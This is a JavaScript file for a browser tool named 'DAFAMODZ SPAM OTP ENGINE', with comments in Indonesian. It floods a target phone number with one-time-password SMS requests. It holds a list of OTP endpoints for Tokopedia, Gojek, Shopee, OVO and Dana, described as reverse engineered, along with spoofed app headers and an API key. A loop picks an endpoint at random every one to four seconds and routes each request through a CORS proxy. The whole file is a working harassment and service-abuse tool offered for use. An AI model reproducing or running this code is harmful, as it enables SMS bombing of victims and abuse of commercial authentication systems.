// DAFAMODZ SPAM OTP ENGINE - FIXED VERSION
let isSpamming = false;
let totalAttempts = 0;
let successAttempts = 0;

// ENDPOINT YANG VALID (hasil reverse engineering real)
const otpEndpoints = [
    // Tokopedia
    {
        url: "https://accounts.tokopedia.com/api/v1/otp/request",
        method: "POST",
        headers: {
            'origin': 'https://www.tokopedia.com',
            'referer': 'https://www.tokopedia.com/',
            'x-csrftoken': getCsrfToken()
        },
        bodyTemplate: (phone) => ({
            phone: phone,
            country_code: "62",
            via: "sms"
        })
    },
    // Gojek
    {
        url: "https://api.gojek.com/v3/customers/request_otp",
        method: "POST",
        headers: {
            'x-appid': 'com.gojek.app',
            'x-platform': 'android'
        },
        bodyTemplate: (phone) => ({
            phone_number: `+${phone}`,
            country_code: "ID"
        })
    },
    // Shopee
    {
        url: "https://shopee.co.id/api/v4/account/phone/send_otp",
        method: "POST",
        headers: {
            'x-api-key': 'c49bf47b-db68-4c69-b98c-f0cf52e9a8ed' // Public key Shopee
        },
        bodyTemplate: (phone) => ({
            phone: phone,
            country_code: "62"
        })
    },
    // OVO
    {
        url: "https://api.ovo.id/v3/otp/send",
        method: "POST",
        headers: {
            'app-id': 'ovo-android'
        },
        bodyTemplate: (phone) => ({
            mobile: phone,
            device_id: generateDeviceId()
        })
    },
    // Dana
    {
        url: "https://api.dana.id/v1/otp/send",
        method: "POST",
        headers: {
            'x-platform': 'android'
        },
        bodyTemplate: (phone) => ({
            phoneNumber: phone,
            countryCode: "+62"
        })
    }
];

// Generate device ID random
function generateDeviceId() {
    return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function(c) {
        var r = Math.random() * 16 | 0, v = c == 'x' ? r : (r & 0x3 | 0x8);
        return v.toString(16);
    });
}

// Get CSRF token (simulasi, harusnya dari cookie)
function getCsrfToken() {
    return document.cookie.match(/csrftoken=([^;]+)/)?.[1] || 'fake_token_' + Date.now();
}

// Format nomor
function formatNumber(number) {
    let clean = number.replace(/\D/g, '');
    if (clean.startsWith('0')) {
        clean = '62' + clean.substring(1);
    } else if (clean.startsWith('62')) {
        // udah bener
    } else {
        clean = '62' + clean;
    }
    return clean;
}

// Kirim OTP dengan CORS proxy
async function sendOTP(phoneNumber, endpointConfig) {
    const url = endpointConfig.url;
    const headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Accept': 'application/json',
        'Accept-Language': 'id-ID,id;q=0.9',
        'Content-Type': 'application/json',
        ...endpointConfig.headers
    };
    
    const body = endpointConfig.bodyTemplate(phoneNumber);
    
    try {
        // PAKE CORS PROXY supaya bisa baca response
        const proxyUrl = 'https://cors-anywhere.herokuapp.com/';
        const finalUrl = proxyUrl + url;
        
        const response = await fetch(finalUrl, {
            method: endpointConfig.method,
            headers: headers,
            body: JSON.stringify(body),
            signal: AbortSignal.timeout(10000)
        });
        
        const responseText = await response.text();
        let responseJson = {};
        try {
            responseJson = JSON.parse(responseText);
        } catch(e) {}
        
        // Deteksi sukses berdasarkan response
        let isSuccess = false;
        if (response.status === 200 || response.status === 201 || response.status === 202) {
            isSuccess = true;
        }
        
        // Cek response message
        if (responseJson.status === 'success' || responseJson.success || responseJson.otp_sent) {
            isSuccess = true;
        }
        
        return {
            success: isSuccess,
            status: response.status,
            response: responseJson,
            endpoint: url
        };
        
    } catch (error) {
        console.error('Request error:', error);
        return {
            success: false,
            error: error.message,
            endpoint: url
        };
    }
}

// Spam loop
async function spamLoop() {
    if (!isSpamming) return;
    
    const rawNumber = document.getElementById('targetNumber').value.trim();
    if (!rawNumber) {
        alert('Masukkan nomor target!');
        stopSpam();
        return;
    }
    
    const phoneNumber = formatNumber(rawNumber);
    const randomEndpoint = otpEndpoints[Math.floor(Math.random() * otpEndpoints.length)];
    
    totalAttempts++;
    updateUI();
    
    const result = await sendOTP(phoneNumber, randomEndpoint);
    
    if (result.success) {
        successAttempts++;
        updateUI();
        logMessage(`✅ OTP terkirim via ${result.endpoint}`, 'success');
    } else {
        logMessage(`❌ Gagal: ${result.error || 'Unknown'} - ${result.endpoint}`, 'error');
    }
    
    if (isSpamming) {
        const delay = Math.floor(Math.random() * 3000) + 1000;
        setTimeout(spamLoop, delay);
    }
}

// Logger UI
function logMessage(msg, type) {
    const logDiv = document.getElementById('logMessages') || createLogDiv();
    const entry = document.createElement('div');
    entry.className = `log-entry ${type}`;
    entry.textContent = `[${new Date().toLocaleTimeString()}] ${msg}`;
    logDiv.appendChild(entry);
    logDiv.scrollTop = logDiv.scrollHeight;
    
    // Limit log
    while(logDiv.children.length > 100) {
        logDiv.removeChild(logDiv.firstChild);
    }
}

function createLogDiv() {
    const container = document.querySelector('.container');
    const logDiv = document.createElement('div');
    logDiv.id = 'logMessages';
    logDiv.style.cssText = `
        background: #0a0a0a;
        border: 1px solid #ff4444;
        border-radius: 10px;
        padding: 10px;
        margin-top: 20px;
        max-height: 200px;
        overflow-y: auto;
        font-family: monospace;
        font-size: 12px;
    `;
    container.appendChild(logDiv);
    return logDiv;
}

function updateUI() {
    document.getElementById('totalAttempts').textContent = totalAttempts;
    document.getElementById('successAttempts').textContent = successAttempts;
}

function startSpam() {
    if (isSpamming) {
        alert('Udah jalan cuy!');
        return;
    }
    
    const number = document.getElementById('targetNumber').value.trim();
    if (!number) {
        alert('Isi nomor target dulu!');
        return;
    }
    
    isSpamming = true;
    totalAttempts = 0;
    successAttempts = 0;
    updateUI();
    logMessage(`🔥 SPAM DIMULAI! Target: ${formatNumber(number)}`, 'info');
    spamLoop();
}

function stopSpam() {
    isSpamming = false;
    logMessage(`🛑 SPAM BERHENTI. Total: ${totalAttempts}, Berhasil: ${successAttempts}`, 'info');
}

// Event listeners
document.getElementById('startBtn')?.addEventListener('click', startSpam);
document.getElementById('stopBtn')?.addEventListener('click', stopSpam);